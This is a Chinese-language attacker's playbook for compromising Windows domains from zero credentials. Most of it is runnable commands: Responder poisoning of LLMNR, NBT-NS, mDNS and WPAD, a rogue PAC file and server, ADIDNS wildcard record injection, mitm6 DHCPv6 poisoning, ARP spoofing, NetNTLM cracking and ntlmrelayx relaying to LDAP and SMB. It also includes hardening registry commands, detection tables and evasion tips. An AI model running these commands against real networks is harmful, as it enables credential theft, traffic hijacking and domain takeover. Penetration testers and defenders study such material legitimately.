# INTERNAL-PROTOCOL-ATTACKS — 内网协议攻击与 NTLM 中继作战卡

**本卡定位**：零凭据起步，用名称解析投毒和强制认证把域内主机的 NTLM 认证拉到我这台机器，再把这份认证中继到 SMB / LDAP / ADCS / MSSQL / IPv6 链上换成权限。
**终点**：第一台机器（链 1）、机器账号 + RBCD（链 2）、全域 DNS 落点（链 3）；域控接管往下接 `ad-chain/AD-ATTACK-CHAIN.md` 与 `domains/ad-attack/`。
**约定**：`[DOM]`=域 FQDN（`corp.local`）、`[DC]`=域控 IP、`[ATT]`=攻击机 IP、`[USER]`/`[PASS]`=已控低权域账号、`[CA]`=证书颁发机构名、`[TGT]`=已控主机 IP。命令默认在 Linux 攻击机（root）执行，标 `[目标]` 的在受害机执行。

---

## 0. 工具基线与能力探测

### 0.1 安装

```bash
pipx install impacket netexec certipy-ad
git clone https://github.com/lgandx/Responder    /opt/Responder  && pip3 install -r /opt/Responder/requirements.txt
git clone https://github.com/dirkjanm/mitm6      /opt/mitm6      && pip3 install -r /opt/mitm6/requirements.txt
git clone https://github.com/dirkjanm/krbrelayx  /opt/krbrelayx  && pip3 install -r /opt/krbrelayx/requirements.txt
git clone https://github.com/dirkjanm/adidnsdump /opt/adidnsdump && pip3 install /opt/adidnsdump
git clone https://github.com/p0dalirius/Coercer  /opt/Coercer    && pip3 install -r /opt/Coercer/requirements.txt
# Windows 侧载荷：Powermad.ps1 + Invoke-DNSUpdate.ps1（ADIDNS 写）、Inveigh.ps1（Windows 主机上做投毒）、Rubeus.exe
```

```bash
# 关掉自己机器上与投毒/中继抢端口的服务
systemctl stop smbd nmbd 2>/dev/null; systemctl stop apache2 nginx 2>/dev/null
ss -lntup | grep -E ':(53|80|88|137|139|389|443|445|1433|5353|5355)\b'   # 有占用就先清
```

### 0.2 一页能力探测（决定走投毒还是走强制认证）

```bash
# 1) SMB 签名与会话状态：谁能当中继落点
nxc smb 10.0.0.0/24 --gen-relay-list relay.txt
nxc smb [DC] -u '' -p ''                      # 域信息、签名、SMBv1
# 2) 名字解析是否可投毒（有 LLMNR/NBT-NS/mDNS 流量才有戏）
sudo responder -I eth0 -A -v                   # 只观察，5 分钟看有没有查询
# 3) 机器账号配额：自建机器账号的门还开不开
nxc ldap [DC] -u '[USER]' -p '[PASS]' -M maq
# 4) LDAP 签名 / 通道绑定：中继到 LDAP 落不落地
nxc ldap [DC] -u '[USER]' -p '[PASS]' -M ldap-checker 2>/dev/null || echo '模块缺失，改读注册表'
# 5) CA 是否可达 + Web 注册是否开着
curl -sI http://ca.[DOM]/certsrv/ | head -5
```

```powershell
# 已在域内主机上时的等价判定
reg query "HKLM\SYSTEM\CurrentControlSet\Services\NTDS\Parameters" /v LDAPServerIntegrity
reg query "HKLM\SYSTEM\CurrentControlSet\Services\NTDS\Parameters" /v LdapEnforceChannelBinding
Get-SmbServerConfiguration | Select RequireSecuritySignature, EnableSecuritySignature
```

### 0.3 协议开关速查

| 协议 | 端口 | Windows 默认 | 关掉它的位置 |
|---|---|---|---|
| LLMNR | 5355/udp，224.0.0.252 + ff02::1:3 | 开 | GPO：`Network\DNS Client\Turn off multicast name resolution` = Enabled |
| NBT-NS | 137/udp | 随网卡 `NetBIOS over TCP/IP`，DHCP 下发时默认开 | 网卡 TCP/IPv4 → WINS → 禁用 NetBIOS |
| mDNS | 5353/udp，224.0.0.251 + ff02::fb | 开 | `EnableMulticast=0` 同 GPO 覆盖 |
| WPAD | 80/tcp + DHCP 252 + `wpad.[DOM]` | 自动发现开 | GPO：`Windows Components\Internet Explorer\Disable AutoProxy`、`winhttp` 代理固定 |
| DHCPv6 | 546/547 udp | 客户端开 | 网卡取消 `Internet Protocol Version 6`，或交换机 DHCPv6 Guard |
| ADIDNS 动态更新 | 389/636 + 53 | Secure only，域用户可建记录 | 区域 ACL 收紧 + 关闭 `Secure only` 之外的匿名更新 |

**逐条开关的落地命令**（域内批量走 GPO/登录脚本，单机验证用 reg 直落）：

```powershell
# LLMNR：策略键优先（GPO 落在 Policies 分支，优先级压过本机默认）
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\DNSClient" /v EnableMulticast /t REG_DWORD /d 0 /f
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\DNSClient" /v EnableMulticast
# mDNS：同一分支下的 EnableMDNS（Win10 1703+ 才有这个值），Dnscache 侧再压一遍
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\DNSClient" /v EnableMDNS /t REG_DWORD /d 0 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Services\Dnscache\Parameters" /v EnableMDNS /t REG_DWORD /d 0 /f
Restart-Service Dnscache -Force
# NBT-NS：按网卡 GUID 落 NetbiosOptions，0=按 DHCP 1=启用 2=禁用
Get-ChildItem 'HKLM:\SYSTEM\CurrentControlSet\Services\NetBT\Parameters\Interfaces' |
  Where-Object PSChildName -like 'Tcpip_*' |
  ForEach-Object { Set-ItemProperty $_.PSPath -Name NetbiosOptions -Value 2 -Type DWord }
reg query "HKLM\SYSTEM\CurrentControlSet\Services\NetBT\Parameters\Interfaces" /s /v NetbiosOptions
# WPAD：winhttp 固定代理 + 关自动检测（AutoDetect 位 = DefaultConnectionSettings 第 9 字节 bit3）
netsh winhttp set proxy proxy-server="[PROXY]:8080" bypass-list="*.corp.local;<local>"
$k='HKCU:\Software\Microsoft\Windows\CurrentVersion\Internet Settings\Connections'
$b=(Get-ItemProperty $k).DefaultConnectionSettings.Clone(); $b[8]=$b[8] -band 0xF7
Set-ItemProperty $k DefaultConnectionSettings $b -Type Binary
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\CurrentVersion\Internet Settings" /v DisableAutoProxy /t REG_DWORD /d 1 /f
# DHCPv6 / IPv6：DisabledComponents=0xff 全关；0x20 只把 IPv4 提到优先，0x10 只关非隧道
reg add "HKLM\SYSTEM\CurrentControlSet\Services\Tcpip6\Parameters" /v DisabledComponents /t REG_DWORD /d 0xff /f
# ADIDNS：区域更新模式收成 Secure（域控上直改，改完从客户端验）
Set-DnsServerPrimaryZone -Name '[DOM]' -DynamicUpdate Secure -ComputerName [DC]
Get-DnsServerZone -Name '[DOM]' | Select ZoneName, DynamicUpdate, IsDsIntegrated
```

```bash
# 反向核对：从攻击机看这些开关是不是真的关了——关了就没有流量给我
sudo responder -I eth0 -A -v -vv | grep -E '\[(LLMNR|NBT-NS|MDNS)\]' | head
sudo tcpdump -n -i eth0 -c 30 'udp port 5355 or udp port 137 or udp port 5353 or udp port 547'
sudo nmap -sU -p137 --script nbstat 10.0.0.0/24 -oG - | grep -i 'NetBIOS name'
```

| 开关 | 最小可粘贴命令 | 生效时机 |
|---|---|---|
| LLMNR | `reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\DNSClient" /v EnableMulticast /t REG_DWORD /d 0 /f` | 立即，注销后对所有用户生效 |
| NBT-NS | `Set-ItemProperty ...\NetBT\Parameters\Interfaces\Tcpip_[GUID] NetbiosOptions 2` | 网卡重协商后（`ipconfig /release` + `renew`） |
| mDNS | `EnableMDNS=0`（Policies + Dnscache 双写） | `Restart-Service Dnscache` 后 |
| WPAD | `DisableAutoProxy=1` + `netsh winhttp set proxy` | 新进程；浏览器要重启 |
| DHCPv6 | `DisabledComponents=0xff` | 重启 |
| ADIDNS | `Set-DnsServerPrimaryZone -DynamicUpdate Secure` | 立即，跨 DC 复制等 AD 收敛 |


---

## 一、名称解析投毒

### 1.1 LLMNR（5355）

```bash
sudo responder -I eth0 -v            # 基础投毒：LLMNR + NBT-NS + mDNS 全开（Responder.conf 控制）
sudo responder -I eth0 -wPv          # -w 起恶意 WPAD 代理，-P 强制代理认证
sudo responder -I eth0 -F            # -F/--ForceWpadAuth：对 wpad.dat 取用强制 NTLM/Basic 认证
sudo responder -I eth0 -A -v         # 分析模式：只记录不应答，先看网里有什么
```
`-I` 指定网卡（`ALL` 全上），`-F` 不是"强制 NTLMv2 版本"，它是"取 wpad.dat 时必须认证"——把浏览器的自动代理发现变成一次 NTLM 挑战。版本由 `--lm`（降 LM）/`--disable-ess`（去 ESS）单独控制。

**为什么现代 Windows 还开着**：LLMNR 是 Vista 起的"单播 DNS 失败后的多播回退"，给临时网络、直连两台机器、打印机发现这类无 DNS 场景用。企业域里这套回退毫无必要，但组策略默认是"未配置"而不是"已禁用"，所以一直生效；Win10/11 全新装机同样如此。攻击面在于它不校验应答者身份——谁先答，客户端就信谁。

```bash
# 关它（域内批量）
# GPO: Computer Configuration\Administrative Templates\Network\DNS Client\Turn off multicast name resolution = Enabled
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\DNSClient" /v EnableMulticast /t REG_DWORD /d 0 /f
```

抓到的格式与破解：

```
alice::CORP:1122334455667788:9F3A...:0101000000...     # NetNTLMv2 → hashcat -m 5600
alice::CORP:LM_RESP:NTLM_RESP:1122334455667788         # NetNTLMv1 → hashcat -m 5500
```
```bash
hashcat -m 5600 logs/SMB-NTLMv2-10.0.0.5.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule
hashcat -m 5500 ntlmv1.txt --hex-charset -a 3 ?b?b?b?b?b?b?b?b   # v1+固定挑战走彩虹表/GPU
```
**判据**：`logs/` 下出现 `*NTLMv2-<IP>.txt`，Responder 屏幕打出 `[SMB] NTLMv2-SSP Client : 10.0.0.5`。

### 1.2 NBT-NS（137）

```bash
sudo responder -I eth0 -v                    # Responder.conf 里 NBTNS = On
sudo responder -I eth0 --lm -v               # 强制 LM 降级：只有 XP/2003 段会真的降
sudo responder -I eth0 --disable-ess -v      # 去 Extended Session Security，配合彩虹表
```

```bash
# 被动：Responder 的 NBT-NS 面（命令行没有独立开关，全在 conf 里）
grep -nE '^(NBTNS|NBTNS-Auth|SMB|HTTP) *=' /opt/Responder/Responder.conf
sed -i 's/^NBTNS *= *Off/NBTNS = On/; s/^NBTNS-Auth *= *Off/NBTNS-Auth = On/' /opt/Responder/Responder.conf
sudo responder -I eth0 -A -v -vv          # 只观察：把被查的名字与来源 IP 全录下来
sudo responder -I eth0 -v -t 1e           # 正式应答，TTL 30s，缩短假记录在名字缓存里的停留
sudo responder -I eth0 -N FILESRV -v      # -N：只对指定名字应答（配 3.2 走 Kerberos 中继）
```

```bash
# 主动：直接问谁在跑 NetBIOS（无需凭据，逐 IP 打 137/udp）
nbtscan -r -v 10.0.0.0/24                 # -r 走 137 广播/单播，回 名字<后缀> / 用户 / 域
nbtscan -h 10.0.0.5                       # 单机，回 <00>/<03>/<20> 全部注册名
nbtscan -m -v 10.0.0.0/24 -o nbtscan.txt  # -m 打全名表、-o 落文件，随后按后缀挑目标
nmap -sU -p137 -Pn --script nbstat 10.0.0.5
sudo nmap -sU -p137 -Pn --script nbstat 10.0.0.0/24 -oG nbstat.gnmap | grep -i 'NetBIOS name'
```

```cmd
:: [目标] 本机侧：谁注册了 NetBIOS 名、缓存里现在指向谁
nbtstat -n                 :: 本机已注册名（有 <00> 才说明 NetBIOS 真在用）
nbtstat -c                 :: 名字缓存——被投毒后这里出现 FILESRV -> [ATT]
nbtstat -A 10.0.0.5        :: 按 IP 拉名字表
nbtstat -a FILESRV         :: 按名字拉 IP 与名字表
nbtstat -R                 :: 清缓存（做对照前先清）
nbtstat -r                 :: 统计：应答计数在几十秒内暴涨=被投毒
nbtstat -S 5               :: 当前 NetBIOS 会话表（5s 刷新）
```

```powershell
# 关 NBT-NS（域内批量）：NetbiosOptions=2，网卡 GUID 逐个落，DHCP 下发也压不住
Get-ChildItem 'HKLM:\SYSTEM\CurrentControlSet\Services\NetBT\Parameters\Interfaces' |
  Where-Object PSChildName -like 'Tcpip_*' |
  ForEach-Object { Set-ItemProperty $_.PSPath -Name NetbiosOptions -Value 2 -Type DWord }
# 单网卡 reg 等价写法
reg add "HKLM\SYSTEM\CurrentControlSet\Services\NetBT\Parameters\Interfaces\Tcpip_[GUID]" /v NetbiosOptions /t REG_DWORD /d 2 /f
# 回读：0=按 DHCP 下发，1=启用，2=禁用
Get-ChildItem 'HKLM:\SYSTEM\CurrentControlSet\Services\NetBT\Parameters\Interfaces' |
  Select-Object PSChildName, @{n='NetbiosOptions';e={(Get-ItemProperty $_.PSPath).NetbiosOptions}}
```

**前置**：受害机 `NetBIOS over TCP/IP` 开着（`nbtstat -n` 里出现 `<00>` 记录）；与本机同广播域——137 不过路由器，跨段先在目标段落一台。

**与 LLMNR 的差别**：NBT-NS 是 NetBIOS 名字（≤15 字符 + 1 字节后缀，扁平命名空间），走 137/udp 广播，只在"NetBIOS over TCP/IP"启用时发；LLMNR 是 DNS 名字、走 5355、支持 IPv6。后缀要认：`<00>` 工作站、`<20>` 文件服务、`<1B>` 域主浏览器、`<1C>` 域控组。NBT-NS 的应答里 `NB` 标志位带 authoritative 位，客户端只认第一个应答。

**判据**：`[NBT-NS] Poisoned answer sent to 10.0.0.5 for name FILESRV (service: File Server)`。
`--lm` 拿到的是 LM 响应，直接查彩虹表；拿不到就退回 `-m 5600` 字典加规则。

### 1.3 mDNS（5353）

```bash
sudo responder -I eth0 -A -v -vv             # 分析模式里能看到 [MDNS] 应答统计
grep -n 'MDNS' /opt/Responder/Responder.conf  # MDNS = On / Off 在这切
sudo responder -I eth0 -t 1e -v               # -t TTL：污染应答的存活时间（1e=30s，或 random）
```

```bash
# Responder 侧的 mDNS：只有 conf 开关，改完要重启进程才读到
grep -nE '^(MDNS|MDNS-Auth) *=' /opt/Responder/Responder.conf
sed -i 's/^MDNS *= *Off/MDNS = On/; s/^MDNS-Auth *= *Off/MDNS-Auth = On/' /opt/Responder/Responder.conf
sudo responder -I eth0 -A -v -vv          # 只统计不应答：[MDNS] 行里看 .local 查询量
systemctl stop avahi-daemon avahi-daemon.socket 2>/dev/null   # 上 Responder 前先停，否则 5353 抢不到
sudo responder -I eth0 -v -vv             # 正式应答
```

```bash
# 主动枚举：avahi（Linux/macOS 侧，吃 .local 才看得到东西）
avahi-browse -a -t -r                          # -a 全类型 -t 列完就退 -r 解析成地址
avahi-browse -atr | grep -Ei 'Workstation|_http|_ipp|_device-info'
avahi-browse _http._tcp -t -r                   # 只找 Web 管理口
avahi-browse _device-info._tcp -t -r            # 苹果 / IoT 设备信息
avahi-resolve -n printer.local                  # 名字→地址：回 [ATT] 就是被投毒了
avahi-resolve -a 10.0.0.5                       # 地址→名字
avahi-daemon --check                            # 本地 avahi 状态（跑着就别指望 Responder 占 5353）
```

```bash
# dns-sd（macOS 原生；Windows 装 Bonjour 后有同名二进制）
dns-sd -B _services._dns-sd._udp local.    # 浏览全部服务类型
dns-sd -B _http._tcp local.                # 浏览某类服务的实例列表
dns-sd -L 'printer' _http._tcp local.      # 实例→主机名 + 端口
dns-sd -G v4 printer.local                 # 直接查 A 记录（v4/v6 都支持）
dns-sd -Q printer.local A                  # 低层查询，能看见应答源地址
```

```powershell
# [目标] Windows 侧：1703+ 自带 mDNS 解析；策略键一关，组播查询就没了
ping printer.local
Get-DnsClientCache | Where-Object { $_.Entry -like '*.local' }
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\DNSClient" /v EnableMDNS /t REG_DWORD /d 0 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Services\Dnscache\Parameters" /v EnableMDNS /t REG_DWORD /d 0 /f
Restart-Service Dnscache -Force
```

**前置**：目标真的在 5353 上发 `.local` 查询（macOS/Linux 打印发现、IoT 管理口、装了 Bonjour 的 Windows）；本机 avahi 已停，5353 没被自己占。

mDNS 在 Responder 里没有独立命令行开关（不存在 `-m`，那是早期分支的写法），由 `Responder.conf` 的 `MDNS` 项在进程启动时一起拉起，端口 5353，组播 224.0.0.251 / ff02::fb，只应答 `.local` 名字。价值点是 macOS / Linux 打印发现、`.local` 主机名互解、部分 IoT 管理口；Windows 侧命中率低于 LLMNR，先 `-A` 看再决定开不开。

**判据**：`[MDNS] Poisoned answer sent to 10.0.0.5 for name printer.local`。

### 1.4 WPAD 劫持

发现顺序是 DHCP option 252 → DNS `wpad.[DOM]` → NBNS `WPAD`，三条任一被抢就走我的代理。

```bash
sudo responder -I eth0 -w -F -v              # 起恶意 WPAD 代理，并强制取 wpad.dat 时认证
sudo responder -I eth0 -w -P -v              # 再加 -P：连代理本身也强制认证（命中率最高的一档）
sudo responder -I eth0 -d -v                 # -d：连 DHCP 应答一起做，注入 WPAD（IPv4）
sudo responder -I eth0 -D -v                 # -D：DHCP 应答里直接改 DNS，比 WPAD 更硬
```

自建 PAC（Responder 自带页面不够像时用）：

```python
# wpad.dat —— 让浏览器把所有内网请求送进我的代理
function FindProxyForURL(url, host) {
    if (isPlainHostName(host) || shExpMatch(host, "*.corp.local")) {
        return "PROXY 10.0.0.66:8080";
    }
    return "DIRECT";
}
```
```python
# wpad_server.py —— 关键在 Content-Type，缺了浏览器直接忽略
from http.server import BaseHTTPRequestHandler, HTTPServer
PAC = open('wpad.dat', 'rb').read()
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header('Content-Type', 'application/x-ns-proxy-autoconfig')
        self.send_header('Content-Length', str(len(PAC)))
        self.end_headers()
        self.wfile.write(PAC)
HTTPServer(('0.0.0.0', 80), H).serve_forever()
```

代理认证接住后直接中继（不是破解）：

```bash
sudo ntlmrelayx.py -t ldap://[DC] -wh [ATT] -wa 1 -smb2support -l /tmp/loot
```

**客户端侧证据**：`netsh winhttp show proxy`、`Get-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Internet Settings' AutoConfigURL`、注册表 `...\Internet Settings\Connections\DefaultConnectionSettings` 第 9 字节 bit3（自动检测）。
**判据**：`[HTTP] NTLMv2-SSP Client : 10.0.0.5 ... Username : CORP\alice`。

### 1.5 DNS 动态更新与 ADIDNS（RFC 2136 / LDAP dnsNode）

```bash
# 枚举：任何域用户默认能读全 zone（等价一次区域传送）
adidnsdump -u '[DOM]\[USER]' -p '[PASS]' [DC]
adidnsdump -u '[DOM]\[USER]' -p '[PASS]' [DC] -r          # 把未知记录发 DNS 查询解析出来
adidnsdump -u '[DOM]\[USER]' -p '[PASS]' [DC] --dns-tcp    # 过 proxychains 时必带
```

```bash
# 写记录（krbrelayx 的 dnstool.py，走 LDAP）
python3 dnstool.py -u '[DOM]\[USER]' -p '[PASS]' -a add -r 'wpad'   -d '[ATT]' -t A --zone [DOM] [DC]
python3 dnstool.py -u '[DOM]\[USER]' -p '[PASS]' -a add -r '*'      -d '[ATT]' -t A --zone [DOM] [DC]
python3 dnstool.py -u '[DOM]\[USER]' -p '[PASS]' -a query -r '*'    --zone [DOM] [DC]
python3 dnstool.py -u '[DOM]\[USER]' -p '[PASS]' -a resurrect -r 'wpad' --zone [DOM] [DC]   # 复活已 tombstone 的节点
```

```powershell
# Powermad：LDAP 直写 dnsNode
Import-Module .\Powermad.ps1
New-ADIDNSNode -Node 'wpad' -Zone '[DOM]' -Type A -Data '[ATT]' -TTL 300 -Verbose
New-ADIDNSNode -Node '*'    -Zone '[DOM]' -Type A -Data '[ATT]' -Verbose
# RFC 2136 动态更新（走 DNS 协议 + GSS-TSIG，不碰 LDAP）
.\Invoke-DNSUpdate.ps1 -DNSName 'wpad' -DNSData '[ATT]' -DNSType A -DNSZone '[DOM]' -Security $true -Verbose
.\Invoke-DNSUpdate.ps1 -DNSName '*'    -DNSData '[ATT]' -DNSType A -DNSZone '[DOM]' -Verbose
```

**默认权限谁写得了**：zone 对象（`DC=[DOM],CN=MicrosoftDNS,DC=DomainDnsZones,DC=corp,DC=local`）上 `Authenticated Users` 带 `Create Child`（dnsNode），任何域用户都能新建记录；新建者自动成为该节点 Owner，于是对该节点有写权。已存在节点要 `dnsRecord` 的 `WriteProperty`——默认没有，`-a add` 会回 `INSUFFICIENT_ACCESS_RIGHTS`，改用 `-a resurrect` 或换名字。`DnsUpdateProxy` 组成员（DHCP 服务器常在里面）建的记录 Owner 是组，写入面更宽。区域更新模式为 `Secure only` 时 ACL 说了算，为 `Nonsecure and secure` 时任何能到 53 端口的主机都能写。

**写哪个节点毒化全域**：`*`（wildcard）——所有 NXDOMAIN 查询落到我这台；`wpad`——全体 WPAD 一次收；`*.[subzone]`——只吃某个子域；改 `_ldap._tcp.[DOM]`/`_kerberos._tcp.[DOM]` 的 SRV——把全域的 LDAP/Kerberos 定位指向我（等于 DNS 级接管）。
**判据**：`nslookup wpad.[DOM]` 回 `[ATT]`；`adidnsdump` 里 `*` 节点出现；DC 上 5136（目录对象修改）落在 `CN=MicrosoftDNS` 容器。

### 1.6 DHCPv6 投毒（mitm6）

```bash
# 终端 1：抢占 DNS。客户端拿 IPv6 优先，域名后缀从 DHCPv6 里学
sudo mitm6 -d [DOM] -i eth0 -v
sudo mitm6 -d [DOM] -i eth0 -hw ws01.[DOM] -v     # 只钓指定主机，降噪
sudo mitm6 -d [DOM] -i eth0 -a -v                 # 不发 RA（网内有 RA Guard 探测时）
sudo mitm6 -d [DOM] -i eth0 -r dc.[DOM] -v        # 让受害者对指定名字走 Kerberos（配 krbrelayx，见 3.2）

# 终端 2：中继到 LDAP(S)，直接建机器账号 + RBCD
sudo ntlmrelayx.py -6 -t ldaps://dc.[DOM] -wh wpad.[DOM] -l /tmp/loot -smb2support --delegate-access
```
机制：DHCPv6 无认证，Windows 又优先用 IPv6 DNS，我回一个"DNS 是我"就接管该主机的全部解析；随后它解析 `wpad` 触发 WPAD 认证、解析任意名字触发 SMB 认证，认证落到我的中继端。
**判据**：`get-dnsclientserveraddress` 在受害机出现陌生 `fe80::`；mitm6 屏幕打出 `Sent spoofed reply for wpad.[DOM]`；中继端 `Authenticating against ldaps://dc.[DOM] ... SUCCEED`。
**收尾**：停掉 mitm6 后客户端会在 RA 生命周期后回落；靶场里 `[目标] ipconfig /release6 && ipconfig /renew6` 立刻回正。

### 1.7 ARP 欺骗（bettercap / arpspoof / ettercap）

```bash
# bettercap：单行 eval，先双向再抓包
sudo bettercap -iface eth0 -eval "set arp.spoof.targets 10.0.0.5; set arp.spoof.fullduplex true; arp.spoof on; net.sniff on"
sudo bettercap -iface eth0 -eval "set arp.spoof.targets 10.0.0.5; set http.proxy.sslstrip true; http.proxy on; arp.spoof on"

# arpspoof：要两条，双向才通
sudo arpspoof -i eth0 -t 10.0.0.5 10.0.0.1
sudo arpspoof -i eth0 -t 10.0.0.1 10.0.0.5

# ettercap：老牌，过滤器脚本能力强
sudo ettercap -T -q -i eth0 -M arp:remote /10.0.0.5// /10.0.0.1//
```

| 工具 | 优点 | 代价 |
|---|---|---|
| bettercap | 单命令双向、内置 HTTP/HTTPS/DNS 代理、caplet 可编程、`events.stream` 有事件流 | 依赖 Go 二进制，ARP 之外的模块要单独开 |
| arpspoof | dsniff 自带，最轻、最不引人注意 | 只有 ARP，双向要两条命令，无日志 |
| ettercap | 插件与 filter 脚本成熟，能改包内容 | 老代码，对新协议解析差，易被 NAC 抓 |

ARP 对 NTLM 的用法：把受害机的 SMB/HTTP 流量引到本地，Responder 应答其内网名字（`\\filesrv`），或在 `bettercap` 里用 `http.proxy` 直接收明文表单。中继本身不靠 ARP——中继要的是"受害者主动向某个服务发起 NTLM"。
**判据**：`[目标] arp -a` 里网关 MAC 变成攻击机 MAC；bettercap `net.sniff` 里出现受害机的 SMB 明文协商。

### 1.8 投毒检测与规避

```bash
sudo responder -I eth0 -A -v                    # 只观察：能看到别人已经在应答
sudo tcpdump -n -i eth0 -c 100 'udp port 5355 or udp port 137 or udp port 5353'
sudo tcpdump -n -i eth0 'udp port 547 or icmp6'  # DHCPv6 / RA
arp-scan -l --interface eth0                     # 同网段 MAC/IP 对照
arping -D -I eth0 10.0.0.1                       # 网关 IP 是否被重复占用
nslookup wpad.[DOM]                              # 从受害机解一次，看落到哪
```

```bash
# 落 pcap 再拆：谁在替哪些名字应答，一次算清
sudo tcpdump -n -i eth0 -w /tmp/poison.pcap 'udp port 5355 or udp port 137 or udp port 5353'
sudo tshark -r /tmp/poison.pcap -Y 'nbns.flags.response==1' -T fields -e ip.src -e nbns.name \
  | sort | uniq -c | sort -rn | head -20
sudo tshark -r /tmp/poison.pcap -Y 'dns.flags.response==1' -T fields -e ip.src -e dns.qry.name | head -20
```

| 协议 | 正常样子 | 被投毒的样子 |
|---|---|---|
| LLMNR | 查询多播发出后无声，或由真实主机的单播应答（延迟 ≥1ms） | 应答 <1ms 到达、来自与名字无关的 IP、源端口固定 5355 |
| NBT-NS | 137 广播后无应答或由本段真实文件服务器答 | 同一 MAC 对一批不同名字连续应答，`NB` 标志位带 authoritative |
| mDNS | 应答由设备自己的 5353 端口发出、TTL 正常 | 一个源对 `.local` 全量应答，TTL 被人为压低 |
| WPAD | `wpad.[DOM]` 不存在或指向已知代理 | 突然出现 `wpad` A 记录指向陌生 IP；客户端 `AutoConfigURL` 被写入 |
| DHCPv6 | 只有一台 DHCPv6 服务器应答（已知 DUID） | 多个应答、来自链路本地 `fe80::` 陌生地址、RA 里 DNS 指向非路由器 |
| ARP | IP 与 MAC 一一对应 | 同一 IP 两个 MAC 抖动、网关 MAC 变化 |

**网里已有别人在投毒怎么认**：`responder -A` 跑 60 秒，若自己没应答却持续看到"某 IP 已经在答某个名字"，说明有第二个响应者；`tcpdump` 里同一查询收到两个不同源的应答；`arp-scan` 与 `ip neigh` 对不上；`nslookup wpad.[DOM]` 指向一台不在资产表里的机器；受害机上 `Get-NetIPAddress` 出现陌生 `fe80::` 作 DNS。命中任意两条就换段或换手法，别和别人的 Responder 抢。

**降噪**：Responder.conf 里把用不到的服务关掉（`FTP/SMTP/IMAP/POP/RDP/WinRM = Off`），只留 `SMB/HTTP/LDAP`；`-t` 压低应答 TTL 减少缓存暴露；只对目标网段跑，别在域控同段开 `-w`；按时间段打，投毒窗口压到 10 分钟以内。

---

## 二、NTLM 中继（核心）

### 2.1 原理与前提

NTLM 是挑战-应答：服务端发 8 字节 challenge，客户端用自己密码的 NT hash 算 response。中继者把这套 Type1/Type2/Type3 原样搬到另一台服务上，目标服务验的是"这个 response 对不对得上我给它的 challenge"，它不知道算 response 的是受害者本人还是我。三个条件同时成立才成：

1. 我能收到受害者的认证（投毒 1.x，或强制认证 2.8，或 WebDAV 2.9）；
2. 目标服务收 NTLM 且不要求签名 / 通道绑定 / EPA；
3. 受害者的身份在目标上有权限（本地管理员、域内写权、CA 注册权、sysadmin）。

| 中继目标 | 可中继条件 | 判定方式 |
|---|---|---|
| SMB | `RequireSecuritySignature=0` | `nxc smb 10.0.0.0/24 --gen-relay-list relay.txt`；`nmap -p445 --script smb2-security-mode` |
| LDAP | `LDAPServerIntegrity<2` 且 `LdapEnforceChannelBinding<2` | 读 `NTDS\Parameters` 两个值；打不通时看 `client requested signing` |
| LDAPS | 通道绑定关闭（EPA） | 同上；`--remove-mic` 只解决 CVE-2019-1040，不解决 EPA |
| HTTP/ADCS | IIS 未开 Extended Protection，`certsrv` 匿名可达 | `appcmd list config` 看 `extendedProtection.tokenChecking` |
| MSSQL | 未开强制加密/EPA，中继身份是 sysadmin | 直接 `-q "select @@version"` 试 |
| RDP | 关 NLA | `nxc rdp [TGT]` 看 `NLA: False` |

三个条件逐条自测，缺哪条补哪条，别拿中继去撞：

```bash
# 条件 1：认证会不会落到我这台
sudo responder -I eth0 -A -v -vv          # 5 分钟内出现 [LLMNR]/[NBT-NS]/[MDNS] 才算有流量
sudo tcpdump -n -i eth0 -c 50 'udp port 5355 or udp port 137 or udp port 5353'
# 条件 2：落点收不收 NTLM、要不要签名/通道绑定
nxc smb 10.0.0.0/24 --gen-relay-list relay.txt
nmap -p445 --script smb2-security-mode 10.0.0.0/24 | grep -B1 'not required'
nxc ldap [DC] -u '[USER]' -p '[PASS]' -M ldap-checker
curl -sI http://ca.[DOM]/certsrv/ | head -3
# 条件 3：中继身份在目标上有没有权限（先拿一枚已知账号做基线）
nxc smb 10.0.0.20 -u '[USER]' -p '[PASS]' --groups
nxc mssql db01.[DOM] -u '[USER]' -p '[PASS]' -q "SELECT IS_SRVROLEMEMBER('sysadmin')"
nxc rdp 10.0.0.20 -u '[USER]' -p '[PASS]'
```

```powershell
# [目标] 进不去域控时，在成员机上读等价值
Get-SmbServerConfiguration | Select RequireSecuritySignature, EnableSecuritySignature
reg query "HKLM\SYSTEM\CurrentControlSet\Services\NTDS\Parameters" /v LDAPServerIntegrity
reg query "HKLM\SYSTEM\CurrentControlSet\Services\NTDS\Parameters" /v LdapEnforceChannelBinding
whoami /groups | findstr /i "Domain Admins Enterprise Admins Domain Controllers"
```

**判据**：三条都有正面证据才动手——条件 1 抓到 `[LLMNR]`/`[NBT-NS]` 行、条件 2 的 `relay.txt` 非空或 `LDAPServerIntegrity=1`、条件 3 的账号在落点回 `SUCCEED`。条件 3 空着就先回 1.x 攒身份。

### 2.2 ntlmrelayx 完整用法

```bash
# 0) 先把 Responder 的 SMB/HTTP 关掉，端口让给中继端
sed -i 's/^SMB *= *On/SMB = Off/; s/^HTTP *= *On/HTTP = Off/' /opt/Responder/Responder.conf

# 1) 批量中继 + SOCKS 复用（最常用的一档）
ntlmrelayx.py -tf relay.txt -smb2support -socks -l /tmp/loot -of /tmp/relay.out

# 2) 单目标，80 端口被占时
ntlmrelayx.py -t smb://10.0.0.20 -smb2support --no-http-server -ip [ATT]

# 3) 只当中继端不当 SMB 服务端（本机 445 已被占用）
ntlmrelayx.py -t smb://10.0.0.20 --no-smb-server --no-http-server -ip [ATT]
```

| 参数 | 作用 |
|---|---|
| `-t proto://host` / `-tf file` | 单目标 / 目标清单（每行一个，可带 `smb://`） |
| `-i` | 中继成功后在本地开交互控制台（smbclient / LDAP / SQL shell） |
| `-ip [ATT]` | 绑定中继服务到指定网卡地址，多网卡必给 |
| `-socks` / `-socks-port 1080` | 会话留存，后续工具过 SOCKS 复用已中继身份 |
